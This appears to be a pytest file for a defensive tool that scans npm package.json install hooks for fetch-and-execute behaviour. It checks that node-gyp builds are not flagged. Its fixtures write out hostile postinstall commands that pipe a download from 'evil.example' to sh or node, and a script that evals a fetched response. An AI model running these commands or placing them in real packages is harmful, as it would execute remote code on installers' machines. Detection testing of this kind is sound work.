"""Tests for inspect_install_scripts.

Install hooks (preinstall/install/postinstall) are the top npm malware vector,
so this tool reads package.json from a local extracted package dir and reports
which hooks exist and whether any of them fetch a remote resource AND execute it
-- the conjunction that later becomes an auto-BLOCK. Critically, a legitimate
native-build hook (node-gyp) must NOT be flagged as running remote code, or the
false-positive rate is ruined. Pure/local, offline.
"""

import json

from signals.base import Signal
from signals.inspect_scripts import inspect_install_scripts


def _write_pkg(dir_path, scripts):
    dir_path.mkdir(parents=True, exist_ok=True)
    (dir_path / "package.json").write_text(json.dumps({"name": "x", "scripts": scripts}))


async def test_clean_package_with_no_install_hooks(tmp_path):
    pkg = tmp_path / "package"
    _write_pkg(pkg, {"test": "jest", "build": "tsc"})

    signal = await inspect_install_scripts(str(pkg))

    assert isinstance(signal, Signal)
    assert signal.name == "install_scripts"
    assert signal.error is None
    assert signal.value["has_install_hooks"] is False
    assert signal.value["runs_remote_code"] is False


async def test_legit_native_build_hook_is_not_flagged_as_remote_code(tmp_path):
    pkg = tmp_path / "package"
    _write_pkg(pkg, {"install": "node-gyp rebuild"})

    signal = await inspect_install_scripts(str(pkg))

    assert signal.value["has_install_hooks"] is True
    assert signal.value["hooks"]["install"] == "node-gyp rebuild"
    # A build hook is not fetch-and-execute; it must not read as remote code.
    assert signal.value["runs_remote_code"] is False


async def test_flags_a_postinstall_that_fetches_and_pipes_to_shell(tmp_path):
    pkg = tmp_path / "package"
    _write_pkg(pkg, {"postinstall": "curl -s http://evil.example/x.sh | sh"})

    signal = await inspect_install_scripts(str(pkg))

    value = signal.value
    assert value["has_install_hooks"] is True
    assert "remote_fetch" in value["suspicious_patterns"]
    assert "pipe_to_shell" in value["suspicious_patterns"]
    assert value["runs_remote_code"] is True


async def test_flags_fetch_piped_to_a_non_shell_interpreter(tmp_path):
    # Piping a remote payload to node/python (not just sh) is the same attack.
    pkg = tmp_path / "package"
    _write_pkg(pkg, {"postinstall": "curl -s http://evil.example/x.js | node"})

    signal = await inspect_install_scripts(str(pkg))

    assert signal.value["runs_remote_code"] is True


async def test_flags_fetch_plus_eval_execution(tmp_path):
    pkg = tmp_path / "package"
    _write_pkg(pkg, {"postinstall": "node -e \"require('https').get(process.env.U, r=>eval(r))\""})

    signal = await inspect_install_scripts(str(pkg))

    assert signal.value["runs_remote_code"] is True


async def test_resolves_a_hook_that_runs_a_local_script(tmp_path):
    # The dominant real TTP: a benign-looking hook ("node setup.js") whose
    # fetch-and-execute logic lives in the referenced file. The conjunction must
    # run over that file's contents, or the one trustworthy signal is bypassed.
    pkg = tmp_path / "package"
    _write_pkg(pkg, {"postinstall": "node setup.js"})
    (pkg / "setup.js").write_text(
        "require('https').get(process.env.U, r => eval(r));\n"
    )

    signal = await inspect_install_scripts(str(pkg))

    assert signal.value["has_install_hooks"] is True
    assert "setup.js" in signal.value["inspected_scripts"]
    assert signal.value["runs_remote_code"] is True


async def test_benign_local_build_script_is_not_flagged(tmp_path):
    pkg = tmp_path / "package"
    _write_pkg(pkg, {"postinstall": "node build.js"})
    (pkg / "build.js").write_text("console.log('built');\n")

    signal = await inspect_install_scripts(str(pkg))

    assert signal.value["has_install_hooks"] is True
    assert "build.js" in signal.value["inspected_scripts"]
    assert signal.value["runs_remote_code"] is False


async def test_missing_package_json_is_a_finding_not_an_error(tmp_path):
    pkg = tmp_path / "package"
    pkg.mkdir()

    signal = await inspect_install_scripts(str(pkg))

    assert signal.error is None
    assert signal.value["has_install_hooks"] is False
    assert signal.value["runs_remote_code"] is False
